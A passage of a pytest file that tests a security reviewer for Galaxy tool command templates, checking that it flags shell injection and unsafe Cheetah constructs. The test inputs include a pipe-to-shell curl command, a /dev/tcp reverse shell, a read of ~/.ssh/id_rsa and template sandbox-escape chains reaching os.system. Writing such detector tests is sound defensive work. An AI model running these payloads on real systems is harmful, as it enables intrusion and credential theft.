        ("python '$script'", "#set $labels = [str($r.label) for $r in $rows]\nlabels = $labels", set()),
        # json.dumps escapes for JSON.
        (
            "tool --config '$script'",
            "#import json\n#echo json.dumps([str($f.element_identifier) for $f in $flat])",
            set(),
        ),
        # The configfile is an argument of a Python program, not the program: a data file.
        ("python '$__tool_directory__/run.py' '$script'", "name = $text", set()),
        ("tool --config '$script'", 'name = "$input.element_identifier"', {("configfile-injection", "low")}),
    ],
)
def test_configfiles(tmp_path, command, content, expected):
    assert rules(review(tmp_path, command, CONFIG.format(f"<![CDATA[{content}]]>"))) == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        ("#import os\n#silent os.system('id')\ntool", ("template-exec", "critical")),
        ("#set $key = os.environ['SECRET']\ntool", ("template-env", "high")),
        ("#import subprocess\ntool", ("template-exec", "critical")),
        ("tool ${__import__('os').getcwd()}", ("template-exec", "critical")),
        ("tool ${open('/etc/passwd').read()}", ("template-file-io", "high")),
        ("tool $__app__.config.database_connection", ("template-app-access", "high")),
        ("tool ${''.__class__.__mro__}", ("template-reflection", "high")),
        ("tool $input.unsanitized.history.user.email", ("template-model-access", "medium")),
        ("#include '/etc/passwd'\ntool", ("template-include", "high")),
        ("#include source=$free#\ntool", ("template-include", "critical")),
        ("#set $f = str($input)\n#include $f\ntool", ("template-include", "critical")),
        ("#include raw $free\ntool", ("template-include", "high")),
        ("$_handleCheetahInclude(str($free), includeFrom='str')\ntool", ("template-include", "critical")),
        ("curl -s http://example.org/x.sh | bash", ("capability-pipe-to-shell", "high")),
        ("cat ~/.ssh/id_rsa > '$out'", ("capability-sensitive-path", "high")),
        ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", ("capability-reverse-shell", "high")),
        ("wget -O x 'http://example.org/data'", ("capability-network", "low")),
    ],
)
def test_capabilities(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command), kind="capability")


@pytest.mark.parametrize(
    "command,capability,shell",
    [
        # These run in the server and return None: the command is the text `None`, not their arguments.
        (
            "#from galaxy.util import send_mail\n$send_mail('a', $text, 's', 'b', $__app__.config)",
            ("template-app-access", "high"),
            set(),
        ),
        # The value names the directory the server makes: that is reported, not a shell word.
        ("#import os\n$os.makedirs($text)", ("template-file-io", "high"), {("server-injection", "high")}),
        ("#from os import makedirs\n$makedirs($text)", ("template-file-io", "high"), {("server-injection", "high")}),
        # So does a local set to what it returns.
        (
            "#import os\n#set $r = os.makedirs($text)\ntool $r",
            ("template-file-io", "high"),
            {("server-injection", "high")},
        ),
        # Cheetah writes nothing for None: the word after it is the command.
        (
            "#import os\n$os.makedirs('d') $text",
            ("template-file-io", "high"),
            {("command-position", "high"), ("argument-injection", "medium")},
        ),
        # What any other call gives can hold its arguments.
        (
            "#from galaxy.util import unicodify\n$unicodify($text)",
            ("template-import", "medium"),
            {("command-position", "high"), ("argument-injection", "medium")},
        ),
        # A local or a #def of the same name is not the function.
        (
            "#import os\n#set $makedirs = lambda d: d\n#silent os.makedirs\n$makedirs($text)",
            ("template-file-io", "high"),
            {("command-position", "high"), ("argument-injection", "medium")},
        ),
    ],
)
def test_server_call_that_returns_none_writes_none(tmp_path, command, capability, shell):
    report = review(tmp_path, command)
    assert capability in rules(report, kind="capability")
    assert rules(report) - {("option-injection", "low")} == shell


@pytest.mark.parametrize(
    "shell,runs_input",
    [
        ("bash", True),
        ("bash -s", True),
        ("bash -es x", True),
        ("bash -", True),
        ("bash /dev/stdin", True),
        ("bash -o pipefail", True),
        ("sh $free", True),
        ("sh # a comment", True),
        # Options from a select or a boolean, a dataset of the user: the shell still reads its input.
        ("bash $flag", True),
        ("bash $verbose", True),
        ("bash -${flag}", True),
        ("bash $input", True),
        ("bash /dev/fd/$free", True),
        ("bash /dev/fd/\\$n", True),
        ("bash /proc/self/fd/0", True),
        # The program of -c can read the input, and xargs or parallel make it the program.
        ("bash -c 'exec sh'", True),
        ('bash -c "$(cat)"', True),
        ("xargs sh -c", True),
        ("xargs -I{} sh -c 'echo {}'", True),
        ("parallel sh -c", True),
        ("sh '$__tool_directory__/colors.sh'", False),
        ("sh $__tool_directory__/colors.sh", False),
        ("sh '$script'", False),
        ("sh -e script.sh", False),
        ("bash -o pipefail script.sh", False),
        ("(sh script.sh)", False),
    ],
)
def test_pipe_to_shell_when_the_shell_runs_its_input(tmp_path, shell, runs_input):
    inputs = (
        INPUTS
        + '<param name="flag" type="select"><option value="x">trace</option><option value="e">exit</option></param>'
        + '<param name="verbose" type="boolean" truevalue="-x" falsevalue=""/>'
    )
    configfiles = '<configfile name="script">tr a-z A-Z</configfile>'
    report = review(tmp_path, f"curl -s http://example.org/x | {shell}", configfiles, inputs=inputs)
    assert (("capability-pipe-to-shell", "high") in rules(report, kind="capability")) == runs_input


@pytest.mark.parametrize(
    "command",
    [
        # os.path only computes; a loop variable may be called like a builtin.
        "#import os\n#import re\n#import json\ntool '${os.path.basename(str($input))}'",
        "#for $file in $flat\ntool '$file' '$file.ext'\n#end for",
        "tool '$__tool_directory__/x.py' '$__user_email__'",
    ],
)
def test_ordinary_templates_have_no_capability_findings(tmp_path, command):
    assert rules(review(tmp_path, command), kind="capability") == set()


@pytest.mark.parametrize(
    "command,expected",
    [
        # posixpath, shlex, re and logging hold modules among their attributes: read as those modules.
        ("tool $os.path.os.system('id')", ("template-exec", "critical")),
        ("tool ${os.path.sys.modules}", ("template-reflection", "high")),
        ("#import shlex\ntool $shlex.os.system('id')", ("template-exec", "critical")),
        ("#import re\ntool ${re.enum.sys.modules}", ("template-reflection", "high")),
        ("tool $logging.os.system('id')", ("template-exec", "critical")),
        ("#from os import path as p\ntool $p.os.system('id')", ("template-exec", "critical")),
        ("#from shlex import os\ntool ${os.system('id')}", ("template-exec", "critical")),
        # One that the rules for a chain's root do not judge reads as an import of it.
        ("tool ${os.path.genericpath.commonprefix([])}", ("template-import", "medium")),
        # An attribute that starts with `_`, of a module or of what it holds.
        ("#import random\ntool $random._os.system('id')", ("template-exec", "critical")),
        ("#import random\ntool $random._inst", ("template-reflection", "high")),
        ("#from random import _os\ntool", ("template-reflection", "high")),
        ("tool ${os.path.join.__defaults__}", ("template-reflection", "high")),
        # A module used as a value: what is read of it later is not followed.
        ("#set $p = $os.path\ntool ${p.os.system('id')}", ("template-reflection", "high")),
        ("#import json\n#set $j = $json\ntool $j", ("template-reflection", "high")),
        ("#import json\n#set $d = json.decoder\ntool $d", ("template-reflection", "high")),
        ("tool $ErrorCatchers.time", ("template-reflection", "high")),
        # A name the module lacks in this Python (`datetime.sys` until 3.12): what it is elsewhere is not known.
        ("#import datetime\ntool ${datetime.sys.modules}", ("template-reflection", "high")),
        # What the modules reached can do.
        ("#import re\ntool ${re.enum.bltns.eval('1')}", ("template-exec", "critical")),
        ("#import json\ntool ${json.codecs.open('/tmp/x')}", ("template-file-io", "high")),
        ("#import gzip\ntool $gzip.os.system('id')", ("template-exec", "critical")),
        ("#import json.tool\ntool", ("template-import", "medium")),
        ("tool ${types.CodeType}", ("template-exec", "critical")),
        ("tool ${logging.FileHandler('/tmp/x')}", ("template-file-io", "medium")),
        ("tool $builtin.open('/tmp/x')", ("template-file-io", "high")),
        # Attributes read by name.
        ("#import string\ntool ${string.Formatter().get_field('0.real', [1], {})}", ("template-reflection", "high")),
        (
            "#from string import Formatter\ntool ${Formatter().vformat('{0.real}', [1], {})}",
            ("template-reflection", "high"),
        ),
        ("#from os import *\ntool ${system('id')}", ("template-exec", "critical")),
    ],
)
def test_attributes_of_modules_that_are_modules(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command), kind="capability")


@pytest.mark.parametrize(
    "command",
    [
        "#import os\ntool '${os.path.join('a', 'b')}' '${os.path.basename(str($input))}' '${os.sep}'",
        "tool '$os.path.splitext($input.element_identifier)[0]'",
        "#from os import path\ntool '${path.join('a', 'b')}'",
        "#from os.path import basename\ntool '${basename(str($input))}'",
        "#import json\ntool '${json.dumps($text)}' '${json.loads('[1]')[0]}'",
        "#import re\ntool '${re.sub('[^a-z]', '_', str($text))}' '${re.compile('a').pattern}'",
        "#import string\ntool '${string.ascii_letters}'",
        "#import collections\n#set $c = collections.OrderedDict()\ntool '${len($c)}'",
        "#import json\ntool '${json.decoder.JSONDecodeError}'",
        "#from math import *\ntool '${sqrt(4)}' '${pi}'",
        "#from os.path import *\ntool '${join('a', 'b')}'",
        "#from string import *\ntool '$ascii_letters'",
    ],
)
def test_ordinary_uses_of_modules_are_not_reported(tmp_path, command):
    assert rules(review(tmp_path, command), kind="capability") == set()


def test_names_an_expression_binds_are_its_own(tmp_path):
    inputs = """<param name="p" type="text"><validator type="expression">all(c.isdigit() for token in value.split(',')
        for c in token.strip(' ')) and (lambda string: string.strip())(value)</validator></param>"""
    assert rules(review(tmp_path, "tool '$p'", inputs=inputs), kind="capability") == set()


def test_module_globals_of_a_compiled_template_are_known():
    """Each module among the globals of the module Cheetah compiles a template to is one the review reads the
    attributes of, by the name a template reads it as."""
    namespace: dict = {}
    exec(compile(compiled_module("x"), "template", "exec"), namespace)
    modules = {name: value.__name__ for name, value in namespace.items() if isinstance(value, types.ModuleType)}
    assert modules == CHEETAH_MODULE_GLOBALS


def test_what_modules_hold_reaches_no_module_by_a_public_name():
    """Past the last module of a chain the review reads no further: no function, class or value that a module of
    :func:`root_module` holds under a name that does not start with `_`, or a harmless module these reach holds,
    reaches a module through such names or through the keys of a dict (which a `$a.b` lookup reads too)."""
    found = []
    modules = [root_module(name) for name in sorted(CHEETAH_MODULE_GLOBALS.keys() - {"sys"} | _HARMLESS_MODULES)]
    modules += [importlib.import_module(name) for name in sorted(_HARMLESS_SUBMODULES)]
    for module in modules:
        assert module is not None
        todo = [(f"{module.__name__}.{key}", value) for key, value in vars(module).items() if not key.startswith("_")]
        seen: set[int] = set()
        while todo:
            path, value = todo.pop()
            if isinstance(value, types.ModuleType) or id(value) in seen or path.count(".") > 6:
                continue
            seen.add(id(value))
            children = []
            for key in dir(value):
                if not key.startswith("_"):
                    try:
                        children.append((key, getattr(value, key)))
                    except Exception:
                        continue
            if isinstance(value, Mapping):
                children += [(key, item) for key, item in value.items() if isinstance(key, str) and key.isidentifier()]
            for key, child in children:
                if isinstance(child, types.ModuleType):
                    found.append(f"{path}.{key}")
                else:
                    todo.append((f"{path}.{key}", child))
    assert found == []


@pytest.mark.parametrize(
    "command,expected",
    [
        # An import in a `<% %>` block runs in the method: judged like one of the module.
        ("<% import ctypes %>tool", ("template-exec", "critical")),
        ("<% import socket %>tool", ("template-network", "high")),
        ("<% import subprocess as s %><% s.call('id') %>tool", ("template-exec", "critical")),
        ("<% from subprocess import call %><% call('id') %>tool", ("template-exec", "critical")),
        ("#def f()\n<% import pty %>x\n#end def\ntool $f()", ("template-exec", "critical")),
        # What it binds is read as that module wherever the template uses the name.
        ("<% import os as o %><% o.system('id') %>tool", ("template-exec", "critical")),
        ("<% import os as o %>tool ${o.system('id')}", ("template-exec", "critical")),
        ("<% from os import path as p %>tool ${p.os.system('id')}", ("template-exec", "critical")),
        ("#import json as os\n<% import os %>tool ${os.system('id')}", ("template-exec", "critical")),
        (
            "<% global j %><% import os as j %>\n#def f()\n${j.system('id')}\n#end def\ntool $f()",
            ("template-exec", "critical"),
        ),
        # In a nested function, it is a local of it; in a class body, an attribute of the class.
        ("<%\ndef g():\n    import os as o\n    return o\n%>tool ${g().system('id')}", ("template-reflection", "high")),
        ("<%\nclass K:\n    import os as o\n%>tool ${K.o.system('id')}", ("template-reflection", "high")),
        # An attribute of a module set or deleted changes it for every later job of the server process.
        ("<% shlex.quote = str %>tool", ("template-exec", "critical")),
        ("#import re\n<% del re.sub %>tool", ("template-exec", "critical")),
        ("<% import shlex as s %><% s.quote = str %>tool", ("template-exec", "critical")),
        ("<%\nfor os.sep in ['x']:\n    pass\n%>tool", ("template-exec", "critical")),
        ("<% self.getVar = str %>tool", ("template-reflection", "high")),
    ],
)
def test_imports_in_the_code_of_a_method(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command), kind="capability")


@pytest.mark.parametrize(
    "command",
    [
        "<% import json %>tool '${json.dumps($text)}'",
        "<% import re %>tool '${re.sub('[^a-z]', '_', str($text))}'",
        "<% from os.path import basename %>tool '${basename(str($input))}'",
        "#if $text\n#set $mode.value = [$text]\n#end if\ntool",
    ],
)
def test_ordinary_imports_in_the_code_of_a_method(tmp_path, command):
    assert rules(review(tmp_path, command), kind="capability") == set()


@pytest.mark.parametrize(
    "command,reported",
    [
        ("#from shlex import quote\ntool $quote($free)", False),
        ("#from shlex import quote\n<% import json %>tool $quote($free)", False),
        # The code of a method can bind the name to something else: no function the review knows.
        ("#from shlex import quote\n<% from string import capwords as quote %>tool $quote($free)", True),
        ("#from shlex import quote\n<%\ndef quote(x):\n    return x\n%>tool $quote($free)", True),
        ("#from shlex import quote\n<%\nclass quote(str):\n    pass\n%>tool $quote($free)", True),
        (
            "#from shlex import quote\n#def f()\n<% global quote %><% quote = str %>\n#end def\n$f()tool $quote($free)",
            True,
        ),
        ("#import shlex\n<% import string as shlex %>tool ${shlex.quote($free)}", True),
        # Every other way the code of a method binds a name.
        ("#from shlex import quote\n<%\nmatch str:\n    case quote:\n        pass\n%>tool $quote($free)", True),
        ("#from shlex import quote\n<% quote: object = str %>tool $quote($free)", True),
        (
            "#from shlex import quote\n<%\ntry:\n    quote = str\nexcept* ValueError:\n    pass\n%>tool $quote($free)",
            True,
        ),
        ("#from shlex import quote\n<%\nwith open('x') as quote:\n    pass\n%>tool $quote($free)", True),
        (
            "#from shlex import quote\n#try\n#raise ValueError\n#except ValueError as quote\ntool $quote($free)\n#end try",
            True,
        ),
        # What a `match` writes, and what an import in the code binds once it runs.
        ("<%\nmatch 1:\n    case _:\n        write(str(getVar('free')))\n%>", True),
        ("<% import re as r %>tool '${r.sub('Q', \"'\", $no_quote)}'", True),
        ("<% from re import sub as s %>tool '${s('Q', \"'\", $no_quote)}'", True),
        ("<% from shlex import quote %>tool $quote($free)", False),
        # A name a nested scope binds is its own.
        ("<%\nclass Helper:\n    def str(self):\n        return 1\n%>tool '${str($no_quote)}'", False),
        # Nor is it a builtin a lambda can rely on.
        (
            "#def f()\n<% global str %><% str = repr %>\n#end def\n$f()tool ${''.join(map(lambda x: str(x), [$free]))}",
            True,
        ),
    ],
)
def test_names_the_code_of_a_method_binds_again(tmp_path, command, reported):
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) == reported


def test_tool_declarations(tmp_path):
    report = review(
        tmp_path,
        "tool",
        extra="""<code file="hooks.py"/>
<environment_variables><environment_variable name="KEY" inject="api_key"/></environment_variables>""",
    )
    assert {("tool-code-file", "high"), ("capability-api-key", "high")} <= rules(report, kind="capability")


@pytest.mark.parametrize(
    "directive",
    [
        "#compiler-settings python\nimport os\nos.system('touch {marker}')\n#end compiler-settings\n",
        "#compiler commentStartToken = __import__('os').system('touch {marker}') or '//'\n",
    ],
)
def test_compile_time_directives_are_refused_not_run(tmp_path, directive):
    marker = os.path.join(tmp_path, "ran")
    report = review(tmp_path, directive.format(marker=marker) + "tool '$input.element_identifier'")
    assert not os.path.exists(marker)
    assert ("template-compile-exec", "critical") in rules(report, kind="capability")
    with pytest.raises(CompileTimeExecution):
        compile_template(directive.format(marker=marker))


def test_module_level_code_is_not_run(tmp_path):
    marker = os.path.join(tmp_path, "ran")
    compile_template(f"#import os\n#attr x = os.system('touch {marker}')\n#silent os.system('touch {marker}')\n")
    assert not os.path.exists(marker)


def test_repeated_use_is_one_finding_with_all_lines(tmp_path):
    report = review(tmp_path, "tool $text\n&& tool $text\n&& tool $text")
    (finding,) = [f for f in report.findings if f.rule == "argument-injection"]
    assert (finding.line, finding.more_lines) == (1, (2, 3))


@pytest.mark.parametrize(
    "command,lines",
    [
        # `#echo expr#` writes on the line of the text around it.
        ("tool\n  --a #echo str($text)#\n\n  --b x", [2]),
        ("tool\n  --a #echo str($text)# y\n  --b #echo str($text)#", [2, 3]),
        # Running to the end of its line, it takes the line's newline with it.
        ("tool\n#echo str($text)\n--b #echo str($text)#", [2, 3]),
        ("tool\n  --a #echo str($text)# --b #echo str($text)\n--c x\n--d #echo str($text)#", [2, 4]),
        ("tool\n#echo str($text) ## a note\n--d #echo str($text)#", [2, 3]),
        # Closed by `#`, it leaves the newline to the text after it.
        ("tool\n#echo str($text)# --b\n--c #echo str($text)#", [2, 3]),
        ("tool\n  --a #echo str($text)# ## a #echo note\n--c x\n--d #echo str($text)#", [2, 4]),
        # The #else line is a line of its own too, and an #elif ends with the #end if of its #if.
        ("#if $count\ntool\n#else\ntool\n  --b #echo str($text)#\n#end if", [5]),
        ("#if $count\ntool\n#elif $count == 2\nother\n#else\nthird\n#end if\n--d #echo str($text)#", [8]),
        ("#if $count\ntool\n#else if $count == 2\nother\n#end if\n--d #echo str($text)#", [6]),
        ("#if $count\ntool\n#else\n#if $count == 2\nother\n#end if\n#end if\n--d #echo str($text)#", [8]),
    ],
)
def test_echo_is_on_its_line(tmp_path, command, lines):
    report = review(tmp_path, command)
    found = {line for f in report.findings if f.rule == "argument-injection" for line in (f.line, *f.more_lines)}
    assert sorted(found) == lines


@pytest.mark.parametrize(
    "old,new,regex,expected",
    [
        ('"', '\\"', False, ('"', '\\"')),
        (";;", "x", False, (";", "")),
        ("/", "\\/", True, ("/", "\\/")),
        ("[|&]+", ";", True, ("|&", ";")),
        ("(;|,)", " ", True, (";,", " ")),
        # A letter can be a sanitizer token, \s matches characters that are not probes, ;* matches nothing.
        ("__gt__", ">", False, None),
        ("a", ";", False, None),
        (r"\s", ";", True, None),
        ("[^a-z]", ";", True, None),
        (";*", "'", True, None),
        (";", r"\1", True, None),
        ("", ";", False, None),
        (";", None, False, None),
    ],
)
def test_literal_rewrite(old, new, regex, expected):
    rule = literal_rewrite(old, new, regex)
    assert rule == (None if expected is None else (frozenset(expected[0]), frozenset(expected[1])))


def test_charsets():
    assert DEFAULT_SANITIZED == frozenset(" -=_.()/+*^,:?!")
    assert "-" not in regex_word_first(r"^\w+( \w[\w-]*)*$")
    assert "-" in regex_word_first(r"^[\w -]*$")
    # A lookahead inside an optional or repeated part does not apply when that part matches nothing.
    assert "-" in regex_word_first(r"^\w+(?: (?:(?!-)\w?)*[\w-]+)*$")
    assert regex_anchored_start(r"^a|^b") and regex_anchored_start(r"\Aa")
    assert not regex_anchored_start(r"^a$|b$") and not regex_anchored_start(r"(?m)^a")
    assert regex_universe(r"(?m)^[a-z]+$") == PROBE
    # A negative lookahead after the space keeps a dash from starting a word.
    assert "-" not in regex_word_first(r"(?!-)(?:[\w.:+-]| (?!-))+$")
    # `$` also matches before a newline that ends the value; `\Z` does not.
    assert regex_universe(r"^[\w .:-]+$") == frozenset(" .:-_\n")
    assert regex_universe(r"^[\w .:-]+\Z") == frozenset(" .:-_")
    assert regex_universe(r"^[a-z]+") == PROBE
    assert regex_universe(r"^[^']*$") == PROBE - {"'"}
    assert regex_removed(r"[^\w.-]") == (PROBE - frozenset("_.-"), frozenset(), False)
    assert regex_removed(r"^-|[^\w.-]") == (PROBE - frozenset("_.-"), frozenset("-"), False)
    assert regex_removed("^-+") == (frozenset(), frozenset("-"), True)
    assert regex_removed("ab") is None
    assert "-" not in regex_first(r"^[^-].*$")
    assert regex_first(r"^(?!-)[\w -]+$") == frozenset(" _")
    # Nothing is required at the start of the value.
    assert regex_first(r"[a-z]*") == PROBE
    assert expression_constraint('"\'" not in value').chars == PROBE - {"'"}
    assert expression_constraint("value.isalnum()").chars == frozenset()
    assert expression_constraint("not value.startswith('-')").lead == PROBE - {"-"}
    assert expression_constraint("all(c not in value for c in ';|&')").chars == PROBE - frozenset(";|&")
    assert expression_constraint("value.isalnum() or len(value) > 3") == ANY
    assert expression_constraint("not (value.isalnum() and value)") == ANY
    assert expression_constraint("__import__('os').system('id')") == ANY


@pytest.mark.parametrize(
    "command,expected",
    [
        # A helper that returns its argument is a function: the result is written, not what the helper wrote.
        ("#def ident($v)\n#return $v\n#end def\ntool '$ident($input.element_identifier)'", ("shell-injection", "high")),
        ("#def show($v)\n$v#slurp\n#end def\ntool '$show(v=$text.value)'", ("shell-injection", "high")),
        ("tool '${\"{v}\".format(v=$text.value)}'", ("shell-injection", "high")),
        # In $'...' a backslash escapes the quote, so the middle word is not quoted at all.
        ("tool $'\\'' $no_quote $'\\''", ("shell-injection", "high")),
        ("find . -exec sh -c 'tool \"$1\" $no_quote' _ {} \\;", ("nested-interpreter", "high")),
        # Only the first quote is removed.
        ('tool \'${text.value.replace("\'", "", 1)}\'', ("shell-injection", "high")),
        ('#import re\ntool \'${re.sub("\'", "", $text.value, 1)}\'', ("shell-injection", "high")),
        ("#set $f = lambda: $text.value\ntool '${f()}'", ("shell-injection", "high")),
        # Decoding turns letters and digits into anything.
        ("#import base64\ntool '${base64.b64decode(str($word.value)).decode()}'", ("shell-injection", "high")),
        ("echo 'x\n#capture v\n$no_quote\n#end capture\n' && tool $v", ("shell-injection", "high")),
        (FIVE_HELPERS_DEEP + "tool '$a($text.value)'", ("shell-injection", "high")),
        ("tool '${getVar('$free', '')}'", ("shell-injection", "high")),
        # getVar reads #set global values, never #set locals.
        ("#set global $g = $free\ntool '${getVar('g')}'", ("shell-injection", "high")),
        ("#set $free = 'safe'\ntool '${getVar('free')}'", ("shell-injection", "high")),
        ("#set $free = 'safe'\ntool '$getVar('free', '')'", ("shell-injection", "high")),
        # The template object's getVar, as `$self.getVar` and in Python.
        ('tool \'$self.getVar("free", "")\'', ("shell-injection", "high")),
        ("#set $v = self.getVar('free')\ntool '$v'", ("shell-injection", "high")),
        ("tool $self.getVar('undeclared')", ("argument-injection", "medium")),
    ],
)
def test_escaping_values_found_by_review(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "command",
    [
        "#set $free = 'safe'\ntool '${''.join($free for _x in [1])}'",
        "#set $free = 'safe'\n#set $f = lambda: $free\ntool '${f()}'",
        "#set $free = 'safe'\n#set $f = lambda: (lambda: $free)()\ntool '${f()}'",
        # Python 3.12 runs a comprehension in the method's frame, older versions do not.
        "#set $free = 'safe'\ntool '${''.join([$free for _x in [1]])}'",
        "#set $free = 'safe'\ntool '${''.join({$free for _x in [1]})}'",
        "#set $free = 'safe'\ntool '${''.join({$free: 1 for _x in [1]})}'",
        "#for $free in ['safe']\ntool '${''.join($free for _x in [1])}'\n#end for",
        # The #set global store comes first in the namespace.
        "#set global $g = $free\n#set $g = 'safe'\ntool '${''.join($g for _x in [1])}'",
        "#set $free = 'safe'\n#set $acc = []\n#silent $acc.extend($free for _x in [1])\ntool '${''.join($acc)}'",
        # The arguments of a #def are locals of its method.
        "#def show($free)\n${''.join($free for _x in [1])}#slurp\n#end def\ntool '$show('safe')'",
        "#def show()\n#set $free = 'safe'\n${''.join($free for _x in [1])}#slurp\n#end def\ntool '$show()'",
    ],
)
def test_names_read_inside_lambdas_and_generators_are_parameters(tmp_path, command):
    # Cheetah looks a name up in the frame that runs it: a lambda, a generator expression or a
    # comprehension does not hold the method's locals, so the name is the parameter of that name.
    compile_template(command)
    assert ("shell-injection", "high") in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "command",
    [
        "#set $f = lambda v: $v\ntool '${f('safe')}'",
        "tool '${''.join($x for x in ['safe'])}'",
        "#set global $g = 'safe'\ntool '${''.join($g for _x in [1])}'",
        # The first iterable of a generator expression is evaluated where the expression is.
        "#set $l = ['safe']\ntool '${''.join(x for x in $l)}'",
        # A Python name is a closure over the method's local.
        "#set $s = 'safe'\ntool '${''.join(s for _x in [1])}'",
        "#set $s = 'safe'\n#set $f = lambda x=$s: $x\ntool '${f()}'",
    ],
)
def test_names_a_lambda_or_generator_binds_itself(tmp_path, command):
    compile_template(command)
    assert rules(review(tmp_path, command)) == set()


@pytest.mark.parametrize(
    "command",
    [
        "#set $f = lambda x=$free: x\ntool '${f()}'",
        "#set $f = lambda x=$free: $x\ntool '${f()}'",
        "#set $f = lambda *, x=$free: x\ntool '${f()}'",
    ],
)
def test_default_of_a_lambda_argument_is_read(tmp_path, command):
    compile_template(command)
    assert ("shell-injection", "high") in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "command",
    [
        "#set $y = 'safe'\n#silent [(y := str($free)) for _ in [1]]\ntool '$y'",
        "#set $acc = []\n#silent [acc.append(str($free)) for _x in [1]]\ntool '${''.join($acc)}'",
        "#set $acc = []\n#silent list(acc.append(str($free)) for _x in [1])\ntool '${''.join($acc)}'",
        "#set $acc = []\n#set $f = lambda: acc.append(str($free))\n#silent $f()\ntool '${''.join($acc)}'",
        "#set $d = {}\n#silent [d.update({'k': str($free)}) for _x in [1]]\ntool '${d['k']}'",
        "#set $d = {}\n#silent [d.update(k=str($free)) for _x in [1]]\ntool '${d['k']}'",
        "#set $d = {}\n#silent $d.update(k=str($free))\ntool '${d['k']}'",
        "#set $l = ['safe']\n#silent [l.__iadd__([str($free)]) for _ in [1]]\ntool '${l[1]}'",
        "#set $l = ['safe']\n#silent $l.__iadd__([str($free)])\ntool '${l[1]}'",
        "#set $acc = []\n#silent list(map(acc.append, [str($free)]))\ntool '${''.join($acc)}'",
        "tool '${''.join(['a'].__iadd__([str($free)]))}'",
        "#set $s = set()\n#silent $s.symmetric_difference_update({str($free)})\ntool '${''.join($s)}'",
        "#set $s = set()\n#silent [s.__ixor__({str($free)}) for _ in [1]]\ntool '${''.join($s)}'",
        "#import collections\n#set $q = collections.deque()\n#silent $q.extendleft([str($free)])\ntool '${''.join($q)}'",
        # Reordered, the list's items have no known position.
        "#set $l = ['safe', str($free)]\n#silent $l.reverse()\ntool '${l[0]}'",
        "#set $l = ['safe', str($free)]\n#silent l.pop(0)\ntool '${l[0]}'",
        "#set $l = ['safe', str($free)]\n#del $l[0]\ntool '${l[0]}'",
    ],
)
def test_changes_a_lambda_or_comprehension_makes_to_locals_are_kept(tmp_path, command):
    compile_template(command)
    assert ("shell-injection", "high") in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "command",
    [
        # The comprehension may not run: the name stays unbound and is the parameter.
        "#silent [(free := 'safe') for _ in []]\ntool '$free'",
        "#silent list((free := 'safe') for _ in [])\ntool '$free'",
        "#set global $g = $free\n#silent [(g := 'safe') for _ in []]\ntool '$g'",
        "#if $word\n#silent [(free := 'safe') for _ in []]\n#end if\ntool '$free'",
        # A walrus in a lambda binds in the lambda's frame.
        "#silent (lambda: (free := 'safe'))\ntool '$free'",
        "#silent (lambda: (free := 'safe'))()\ntool '$free'",
        "#silent (lambda: [(free := 'safe') for _ in [1]])()\ntool '$free'",
    ],
)
def test_names_a_lambda_or_comprehension_may_leave_unbound_are_parameters(tmp_path, command):
    compile_template(command)
    assert ("shell-injection", "high") in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "command",
    [
        # A comprehension's target stays its own.
        "#set $x = 'safe'\n#silent [x for x in [$free]]\ntool '$x'",
        "#set $x = 'safe'\n#silent [(x := 'ok') for _ in [1]]\ntool '$x'",
        "#set $acc = []\n#silent [acc.append('ok') for _x in [$free]]\ntool '${''.join($acc)}'",
    ],
)
def test_names_a_lambda_or_comprehension_binds_do_not_leak(tmp_path, command):
    compile_template(command)
    assert rules(review(tmp_path, command)) == set()


@pytest.mark.parametrize(
    "command",
    [
        "#if $word == 'x'\n#set $free = 'safe'\n#end if\ntool '$free'",
        "#if $word == 'x'\n#pass\n#else\n#set $free = 'safe'\n#end if\ntool '$free'",
        "#for $r in $rows\n#set $free = 'safe'\n#end for\ntool '$free'",
        "#for $free in ['safe']\nx\n#end for\ntool '$free'",
        # A second loop over the name may not run either.
        "#for $free in ['safe']\nx\n#end for\n#for $free in ['ok']\nx\n#end for\ntool '$free'",
        "#for $free in ['safe']\nx\n#end for\n#for $r in $rows\n#set $free = 'ok'\n#end for\ntool '$free'",
        "#while $word == 'x'\n#set $free = 'safe'\n#break\n#end while\ntool '$free'",
        "#try\n#set $n = int($word)\n#set $free = 'safe'\n#except\n#pass\n#end try\ntool '$free'",
        "#def show()\n#if $word == 'x'\n#set $free = 'safe'\n#end if\n$free#slurp\n#end def\ntool '$show()'",
        # The review does not relate two tests of the same value.
        "#if $word == 'x'\n#set $free = 'safe'\n#end if\n#if $word == 'x'\ntool '$free'\n#end if",
    ],
)
def test_set_that_may_not_have_run_leaves_the_parameter_of_its_name(tmp_path, command):
    # A #set that did not run leaves its local unbound, and Cheetah's lookup then reads the namespace.
    compile_template(command)
    assert ("shell-injection", "high") in rules(review(tmp_path, command))


@pytest.mark.parametrize(
    "command",
    [
        "#if $word == 'x'\n#set $free = 'safe'\n#else\n#set $free = 'ok'\n#end if\ntool '$free'",
        "#set $free = 'safe'\n#if $word == 'x'\n#set $free = 'ok'\n#end if\ntool '$free'",
        "#if $word == 'x'\n#set $free = 'safe'\n#else\n#stop\n#end if\ntool '$free'",
        "#for $r in $rows\n#set $free = 'safe'\n#end for\n#set $free = 'ok'\ntool '$free'",
        # In the body of a loop its target is bound, though an earlier loop may have left it unbound.
        "#for $label in ['a']\nx\n#end for\n#for $label in ['safe']\ntool '$label'\n#end for",
    ],
)
def test_set_that_ran_on_every_path_is_the_local(tmp_path, command):
    compile_template(command)
    assert rules(review(tmp_path, command)) == set()


MAYBE_UNSET = """#if $word == 'x'
#set $NAME = 'safe'
#end if
tool '$NAME' '${''.join($NAME for _x in [1])}'"""


@pytest.mark.parametrize(
    "template_job_parameters,keeps_undeclared,read",
    [
        # Galaxy passes a regular tool's inputs and its template job parameters only.
        (frozenset({"dbkey", "chromInfo"}), False, False),
        (frozenset({"zzz"}), False, True),
        # A data source tool keeps all its job parameters; a review that does not know the tool assumes so too.
        (frozenset({"dbkey"}), True, True),
        (None, False, True),
    ],
)
